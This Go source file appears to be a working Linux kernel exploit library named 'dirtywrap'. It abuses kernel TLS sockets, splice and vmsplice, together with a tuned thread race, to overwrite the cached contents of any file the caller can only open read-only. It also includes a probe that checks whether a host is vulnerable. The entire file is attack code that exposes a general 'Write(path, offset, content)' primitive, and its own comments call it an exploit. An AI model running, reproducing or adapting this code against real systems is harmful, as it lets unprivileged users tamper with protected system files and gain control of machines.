//go:build linux

package dirtywrap

import (
	"bytes"
	"errors"
	"fmt"
	"io"
	"os"
	"runtime"
	"strconv"
	"sync/atomic"
	"syscall"
	"time"
	"unsafe"
)

const (
	solTCP  = 6
	tcpULP  = 31
	solTLS  = 282
	tlsTX   = 1
	msgMore = 0x8000
	// MSG_DONTWAIT differs between platforms; this package is Linux-only.
	msgDontWait  = 0x40
	spliceFMore  = 4
	afInet       = syscall.AF_INET
	afUnix       = syscall.AF_UNIX
	sockStream   = syscall.SOCK_STREAM
	pageSize     = 4096
	raceMaxChunk = 15
	drainBufSize = 8192
	raceSize     = 16
)

// AES-GCM-128 crypto_info with an all-zero key:
// version = TLS 1.2 (0x0303), cipher_type = 51 (AES_GCM_128), then 37 zeros.
// The key is irrelevant: the record is deliberately corrupted, not decrypted.
var tlsCryptoInfo = [40]byte{0x03, 0x03, 0x33}

// raceSignalDelay is a tunable busy-spin after signaling the race helper and
// before entering splice(). It is read once from PCCE_DW_RACE_DELAY for tuning.
var raceSignalDelay = func() int {
	if v := os.Getenv("PCCE_DW_RACE_DELAY"); v != "" {
		if n, err := strconv.Atoi(v); err == nil && n >= 0 {
			return n
		}
	}
	return 0
}()

// Write overwrites content at offset in the page cache of path using DirtyWrap.
// The target file is opened read-only, matching the bug's unprivileged
// prerequisites. The on-disk file is never modified.
func Write(path string, offset int64, content []byte) error {
	_, err := WriteResultWithOptions(path, offset, content, Options{})
	return err
}

// WriteWithOptions is Write with explicit options.
func WriteWithOptions(path string, offset int64, content []byte, opts Options) error {
	_, err := WriteResultWithOptions(path, offset, content, opts)
	return err
}

// WriteResultWithOptions is WriteWithOptions and also reports which route
// (deterministic or race) landed the first bytes.
func WriteResultWithOptions(path string, offset int64, content []byte, opts Options) (string, error) {
	if offset < 0 {
		return "", fmt.Errorf("invalid negative offset %d", offset)
	}
	if len(content) == 0 {
		return "", nil
	}

	file, err := os.Open(path)
	if err != nil {
		return "", fmt.Errorf("open target file %q: %w", path, err)
	}
	defer file.Close()

	info, err := file.Stat()
	if err != nil {
		return "", fmt.Errorf("stat target file %q: %w", path, err)
	}
	size := info.Size()
	if offset > size {
		return "", fmt.Errorf("offset %d is outside target file %q with size %d", offset, path, size)
	}
	if int64(len(content)) > size-offset {
		return "", fmt.Errorf("write length %d at offset %d would enlarge target file %q with size %d", len(content), offset, path, size)
	}

	return writeFD(int(file.Fd()), offset, content, opts)
}

// Probe verifies that DirtyWrap can modify page cache by writing to a private
// temporary file and reading it back through the page cache.
func Probe() error {
	_, err := ProbeWithTimeout(ProbeTimeout)
	return err
}

// ProbeWithTimeout is Probe with an explicit timeout and route information.
func ProbeWithTimeout(timeout time.Duration) (ProbeInfo, error) {
	var info ProbeInfo
	start := time.Now()
	f, err := os.CreateTemp("", "pcce-dirtywrap-probe-*")
	if err != nil {
		f, err = os.CreateTemp(".", "pcce-dirtywrap-probe-*")
	}
	if err != nil {
		return info, fmt.Errorf("create probe file: %w", err)
	}
	path := f.Name()
	defer os.Remove(path)

	if _, err := f.Write(bytes.Repeat([]byte("A"), pageSize)); err != nil {
		f.Close()
		return info, fmt.Errorf("write probe file: %w", err)
	}
	if err := f.Close(); err != nil {
		return info, fmt.Errorf("close probe file: %w", err)
	}

	want := []byte("PCCE")
	route, err := WriteResultWithOptions(path, 0, want, Options{Timeout: timeout})
	info.Duration = time.Since(start)
	if err != nil {
		return info, fmt.Errorf("dirty-wrap probe write failed: %w", err)
	}
	info.Route = route
	got, err := os.ReadFile(path)
	if err != nil {
		return info, fmt.Errorf("read probe file: %w", err)
	}
	if len(got) < len(want) || !bytes.Equal(got[:len(want)], want) {
		return info, fmt.Errorf("probe write was not visible through page cache")
	}
	return info, nil
}

// --- raw syscall helpers ---

func sendRaw(fd int, buf []byte, flags int) (int, error) {
	if len(buf) == 0 {
		return 0, nil
	}
	for {
		r, _, errno := syscall.Syscall6(
			syscall.SYS_SENDTO,
			uintptr(fd),
			uintptr(unsafe.Pointer(&buf[0])),
			uintptr(len(buf)),
			uintptr(flags),
			0,
			0,
		)
		runtime.KeepAlive(buf)
		if errno == syscall.EINTR {
			continue
		}
		if errno != 0 {
			return 0, errno
		}
		return int(r), nil
	}
}

func sendAll(fd int, buf []byte, flags int) error {
	for len(buf) > 0 {
		n, err := sendRaw(fd, buf, flags)
		if err != nil {
			return err
		}
		if n <= 0 {
			return io.ErrShortWrite
		}
		if n >= len(buf) {
			return nil
		}
		buf = buf[n:]
	}
	return nil
}

func recvRaw(fd int, buf []byte, flags int) (int, error) {
	for {
		r, _, errno := syscall.Syscall6(
			syscall.SYS_RECVFROM,
			uintptr(fd),
			uintptr(unsafe.Pointer(&buf[0])),
			uintptr(len(buf)),
			uintptr(flags),
			0,
			0,
		)
		runtime.KeepAlive(buf)
		if errno == syscall.EINTR {
			continue
		}
		if errno != 0 {
			return 0, errno
		}
		return int(r), nil
	}
}

func setsockoptRaw(fd, level, opt int, value []byte) error {
	var ptr uintptr
	if len(value) > 0 {
		ptr = uintptr(unsafe.Pointer(&value[0]))
	}
	_, _, errno := syscall.Syscall6(
		syscall.SYS_SETSOCKOPT,
		uintptr(fd),
		uintptr(level),
		uintptr(opt),
		ptr,
		uintptr(len(value)),
		0,
	)
	runtime.KeepAlive(value)
	if errno != 0 {
		return errno
	}
	return nil
}

// spliceLoop moves exactly total bytes from src to dst. If off is non-nil it
// is passed as the input file offset and updated by the kernel.
func spliceLoop(src int, off *int64, dst int, total int64, flags int) error {
	var offPtr uintptr
	if off != nil {
		offPtr = uintptr(unsafe.Pointer(off))
	}
	done := int64(0)
	for done < total {
		r, _, errno := syscall.Syscall6(
			syscall.SYS_SPLICE,
			uintptr(src),
			offPtr,
			uintptr(dst),
			0,
			uintptr(total-done),
			uintptr(flags),
		)
		runtime.KeepAlive(off)
		if errno == syscall.EINTR {
			continue
		}
		if errno != 0 {
			return errno
		}
		if r == 0 {
			return io.ErrUnexpectedEOF
		}
		done += int64(r)
	}
	return nil
}

func vmspliceOne(fd int, buf *[4096]byte) error {
	iov := struct {
		base unsafe.Pointer
		len  uintptr
	}{
		base: unsafe.Pointer(&buf[0]),
		len:  1,
	}
	for {
		r, _, errno := syscall.Syscall6(
			syscall.SYS_VMSPLICE,
			uintptr(fd),
			uintptr(unsafe.Pointer(&iov)),
			1,
			0,
			0,
			0,
		)
		runtime.KeepAlive(buf)
		if errno == syscall.EINTR {
			continue
		}
		if errno != 0 {
			return errno
		}
		if r != 1 {
			return io.ErrUnexpectedEOF
		}
		return nil
	}
}

func preadFull(fd int, buf []byte, offset int64) error {
	done := 0
	for done < len(buf) {
		n, err := syscall.Pread(fd, buf[done:], offset+int64(done))
		if err == syscall.EINTR {
			continue
		}
		if err != nil {
			return err
		}
		if n == 0 {
			return io.ErrUnexpectedEOF
		}
		done += n
	}
	return nil
}

// --- kTLS session ---

type raceHelper struct {
	state   atomic.Int32
	length  atomic.Int32
	payload [raceSize]byte
	done    chan struct{}
}

type session struct {
	sock    int
	pipeR   int
	pipeW   int
	spA     int
	spB     int
	gadget  [4096]byte
	drain   []byte
	race    *raceHelper
	pinMask []byte
}

// Affinity helpers: the race route needs the sender and the splicer running
// concurrently. Pinning the main thread and helper to different allowed CPUs
// keeps them off the same runqueue, especially inside CPU-throttled containers.

func getAffinityMask() ([]byte, error) {
	mask := make([]byte, 128)
	_, _, errno := syscall.Syscall6(
		syscall.SYS_SCHED_GETAFFINITY,
		0,
		uintptr(len(mask)),
		uintptr(unsafe.Pointer(&mask[0])),
		0,
		0,
		0,
	)
	runtime.KeepAlive(mask)
	if errno != 0 {
		return nil, errno
	}
	return mask, nil
}

func setAffinityMask(mask []byte) error {
	if len(mask) == 0 {
		return fmt.Errorf("empty affinity mask")
	}
	_, _, errno := syscall.Syscall6(
		syscall.SYS_SCHED_SETAFFINITY,
		0,
		uintptr(len(mask)),
		uintptr(unsafe.Pointer(&mask[0])),
		0,
		0,
		0,
	)
	runtime.KeepAlive(mask)
	if errno != 0 {
		return errno
	}
	return nil
}

func maskSingleCPU(size, cpu int) []byte {
	mask := make([]byte, size)
	if cpu >= 0 && cpu/8 < len(mask) {
		mask[cpu/8] = 1 << uint(cpu%8)
	}
	return mask
}

func maskCPUs(mask []byte) []int {
	var cpus []int
	for i, b := range mask {
		for bit := range 8 {
			if b&(1<<uint(bit)) != 0 {
				cpus = append(cpus, i*8+bit)
			}
		}
	}
	return cpus
}

func newSession() (*session, error) {
	s := &session{
		sock:  -1,
		pipeR: -1,
		pipeW: -1,
		spA:   -1,
		spB:   -1,
		drain: make([]byte, drainBufSize),
	}

	sock, err := syscall.Socket(afInet, sockStream, 0)
	if err != nil {
		return nil, fmt.Errorf("create TCP socket: %w", err)
	}
	s.sock = sock

	// Loopback self-connect: bind an ephemeral port, then connect to it.
	if err := syscall.Bind(sock, &syscall.SockaddrInet4{Addr: [4]byte{127, 0, 0, 1}}); err != nil {
		s.close()
		return nil, fmt.Errorf("bind loopback socket: %w", err)
	}
	local, err := syscall.Getsockname(sock)
	if err != nil {
		s.close()
		return nil, fmt.Errorf("getsockname: %w", err)
	}
	local4, ok := local.(*syscall.SockaddrInet4)
	if !ok {
		s.close()
		return nil, fmt.Errorf("unexpected getsockname type %T", local)
	}
	if err := syscall.Connect(sock, &syscall.SockaddrInet4{Port: local4.Port, Addr: [4]byte{127, 0, 0, 1}}); err != nil {
		s.close()
		return nil, fmt.Errorf("self-connect loopback socket: %w", err)
	}

	if err := setsockoptRaw(sock, solTCP, tcpULP, []byte("tls")); err != nil {
		s.close()
		return nil, fmt.Errorf("attach kTLS ULP (is the tls module loaded?): %w", err)
	}
	info := tlsCryptoInfo
	if err := setsockoptRaw(sock, solTLS, tlsTX, info[:]); err != nil {
		s.close()
		return nil, fmt.Errorf("enable kTLS TX: %w", err)
	}

	var pipeFDs [2]int
	if err := syscall.Pipe(pipeFDs[:]); err != nil {
		s.close()
		return nil, fmt.Errorf("create pipe: %w", err)
	}
	s.pipeR, s.pipeW = pipeFDs[0], pipeFDs[1]

	sp, err := syscall.Socketpair(afUnix, sockStream, 0)
	if err != nil {
		s.close()
		return nil, fmt.Errorf("create socketpair: %w", err)
	}
	s.spA, s.spB = sp[0], sp[1]

	return s, nil
}

func (s *session) close() {
	if s.race != nil {
		s.race.state.Store(5)
		<-s.race.done
		s.race = nil
	}
	for _, fd := range []int{s.spA, s.spB, s.pipeR, s.pipeW, s.sock} {
		if fd >= 0 {
			syscall.Close(fd)
		}
	}
	s.spA, s.spB, s.pipeR, s.pipeW, s.sock = -1, -1, -1, -1, -1
}

func (s *session) splicePipeToSock(n int, flags int) error {
	return spliceLoop(s.pipeR, nil, s.sock, int64(n), flags)
}

func (s *session) spliceFileToPipe(fd int, offset int64, n int) error {
	off := offset
	return spliceLoop(fd, &off, s.pipeW, int64(n), 0)
}

func (s *session) spliceSockpairToPipe(n int) error {
	return spliceLoop(s.spB, nil, s.pipeW, int64(n), 0)
}

func (s *session) deterministicPass(fd int, offset int64, data []byte) error {
	n := len(data)
	if err := s.spliceFileToPipe(fd, offset, n); err != nil {
		return fmt.Errorf("splice target page into pipe: %w", err)
	}
	if err := s.splicePipeToSock(n, spliceFMore); err != nil {
		return fmt.Errorf("splice target page into kTLS socket: %w", err)
	}

	var fill [16]byte
	for i := range fill {
		fill[i] = 'C'
	}
	if err := sendAll(s.spA, fill[:], 0); err != nil {
		return fmt.Errorf("send adjacent socketpair bytes: %w", err)
	}
	if err := s.spliceSockpairToPipe(len(fill)); err != nil {
		return fmt.Errorf("splice adjacent bytes into pipe: %w", err)
	}
	if err := s.splicePipeToSock(len(fill), spliceFMore); err != nil {
		return fmt.Errorf("splice adjacent bytes into kTLS socket: %w", err)
	}
	if err := sendAll(s.sock, data, msgMore); err != nil {
		return fmt.Errorf("send payload over kTLS socket: %w", err)
	}
	return nil
}

func (s *session) startRaceHelper() {
	h := &raceHelper{done: make(chan struct{})}
	s.race = h
	ready := make(chan struct{})
	go raceHelperLoop(s.sock, h, s.pinMask, ready)
	<-ready
}

func raceHelperLoop(sock int, h *raceHelper, pinMask []byte, ready chan<- struct{}) {
	runtime.LockOSThread()
	var restoreMask []byte
	if len(pinMask) > 0 {
		if orig, err := getAffinityMask(); err == nil {
			if err := setAffinityMask(pinMask); err == nil {
				restoreMask = orig
			}
		}
	}
	close(ready)
	defer func() {
		if restoreMask != nil {
			_ = setAffinityMask(restoreMask)
		}
		runtime.UnlockOSThread()
		close(h.done)
	}()

	for {
		state := h.state.Load()
		switch state {
		case 1:
			_ = sendAll(sock, h.payload[:1], msgMore)
			h.state.Store(2)
		case 3:
			n := int(h.length.Load())
			_ = sendAll(sock, h.payload[:n], msgMore)
			h.state.Store(4)
		case 5:
			return
		default:
			// Spin; the race window is between this thread's send and the
			// main thread's splice. Done states (0, 2, 4) are waited out by
			// the main thread before it advances to the next state.
			for h.state.Load() == state {
			}
		}
	}
}

func (s *session) racePass(fd int, offset int64, data []byte) error {
	n := len(data)
	filler := raceSize - n
	if filler < 0 {
		return fmt.Errorf("race chunk %d exceeds %d", n, raceMaxChunk)
	}
	if s.race == nil {
		s.startRaceHelper()
	}

	h := s.race
	h.payload[0] = 0x90
	copy(h.payload[1:], data)
	h.length.Store(int32(n + 1))
	h.state.Store(1)
	for h.state.Load() != 2 {
	}

	var fill [16]byte
	for i := range filler {
		fill[i] = 'C'
	}
	if err := sendAll(s.spA, fill[:filler], 0); err != nil {
		return fmt.Errorf("race: send filler bytes: %w", err)
	}
	if err := s.spliceFileToPipe(fd, offset, n); err != nil {
		return fmt.Errorf("race: splice target page into pipe: %w", err)
	}
	if err := s.spliceSockpairToPipe(filler); err != nil {
		return fmt.Errorf("race: splice filler into pipe: %w", err)
	}
	if err := vmspliceOne(s.pipeW, &s.gadget); err != nil {
		return fmt.Errorf("race: vmsplice gadget page: %w", err)
	}

	h.state.Store(3)
	for i := 0; i < raceSignalDelay; i++ {
		_ = h.state.Load()
	}
	err := s.splicePipeToSock(n+filler+1, 0)
	for h.state.Load() != 4 {
	}
	if err != nil {
		return fmt.Errorf("race: splice pipe into kTLS socket: %w", err)
	}
	h.state.Store(0)
	return nil
}

func (s *session) flushRecord() error {
	if err := sendAll(s.sock, []byte{'Z'}, 0); err != nil {
		return fmt.Errorf("flush kTLS record: %w", err)
	}
	for {
		n, err := recvRaw(s.sock, s.drain, msgDontWait)
		if err != nil {
			if errors.Is(err, syscall.EAGAIN) || errors.Is(err, syscall.EWOULDBLOCK) {
				return nil
			}
			if errors.Is(err, syscall.EINTR) {
				continue
			}
			return err
		}
		if n == 0 {
			return nil
		}
	}
}

func firstMismatch(fd int, offset int64, content, readBuf []byte) (int, error) {
	if err := preadFull(fd, readBuf[:len(content)], offset); err != nil {
		return -1, fmt.Errorf("read target page cache: %w", err)
	}
	for i := range content {
		if readBuf[i] != content[i] {
			return i, nil
		}
	}
	return -1, nil
}

func writeFD(fd int, offset int64, content []byte, opts Options) (string, error) {
	if offset < 0 {
		return "", fmt.Errorf("invalid negative offset %d", offset)
	}
	if len(content) == 0 {
		return "", nil
	}

	// The exploit relies on allocations from the calling thread's per-thread
	// buffer and on the helper thread running concurrently during the race.
	runtime.LockOSThread()
	defer runtime.UnlockOSThread()

	prevProcs := runtime.GOMAXPROCS(0)
	if prevProcs < 2 {
		runtime.GOMAXPROCS(2)
		defer runtime.GOMAXPROCS(prevProcs)
	}

	// Pin main and helper threads to separate allowed CPUs when possible.
	var helperMask []byte
	if origMask, err := getAffinityMask(); err == nil {
		cpus := maskCPUs(origMask)
		if len(cpus) >= 2 {
			mainMask := maskSingleCPU(len(origMask), cpus[0])
			if err := setAffinityMask(mainMask); err == nil {
				defer func() { _ = setAffinityMask(origMask) }()
				helperMask = maskSingleCPU(len(origMask), cpus[1])
			}
		}
	}

	s, err := newSession()
	if err != nil {
		return "", err
	}
	s.pinMask = helperMask
	defer s.close()

	timeout := opts.Timeout
	if timeout <= 0 {
		timeout = DefaultTimeout
	}
	deadline := time.Now().Add(timeout)

	readBuf := make([]byte, len(content))
	pos, err := firstMismatch(fd, offset, content, readBuf)
	if err != nil {
		return "", err
	}
	if pos < 0 {
		return "", nil
	}

	deterministic := !opts.ForceRace
	route := ""
	for pos >= 0 {
		if time.Now().After(deadline) {
			return route, fmt.Errorf("dirty-wrap write did not land within %s (patched kernel or kTLS unavailable?)", timeout)
		}

		n := len(content) - pos
		pageRem := pageSize - int((offset+int64(pos))%pageSize)
		if n > pageRem {
			n = pageRem
		}
		if !deterministic && n > raceMaxChunk {
			n = raceMaxChunk
		}

		chunk := content[pos : pos+n]
		usedDeterministic := deterministic
		if deterministic {
			err = s.deterministicPass(fd, offset+int64(pos), chunk)
		} else {
			err = s.racePass(fd, offset+int64(pos), chunk)
		}
		if err != nil {
			if deterministic {
				// Older kernels can reject or mishandle the splice layout.
				// Keep the record clean and retry with the race route.
				_ = s.flushRecord()
				deterministic = false
				continue
			}
			return route, err
		}
		if err := s.flushRecord(); err != nil {
			return route, err
		}

		nxt, err := firstMismatch(fd, offset, content, readBuf)
		if err != nil {
			return route, err
		}
		if nxt != pos && route == "" {
			if usedDeterministic {
				route = "deterministic"
			} else {
				route = "race"
			}
		}
		if usedDeterministic && nxt == pos {
			// The deterministic splice_to_socket layout did not land; switch
			// to the older-kernel race route for the rest of the write.
			deterministic = false
		}
		if nxt != pos {
			// Timeout bounds periods without progress, not total write time.
			deadline = time.Now().Add(timeout)
		}
		pos = nxt
	}
	return route, nil
}
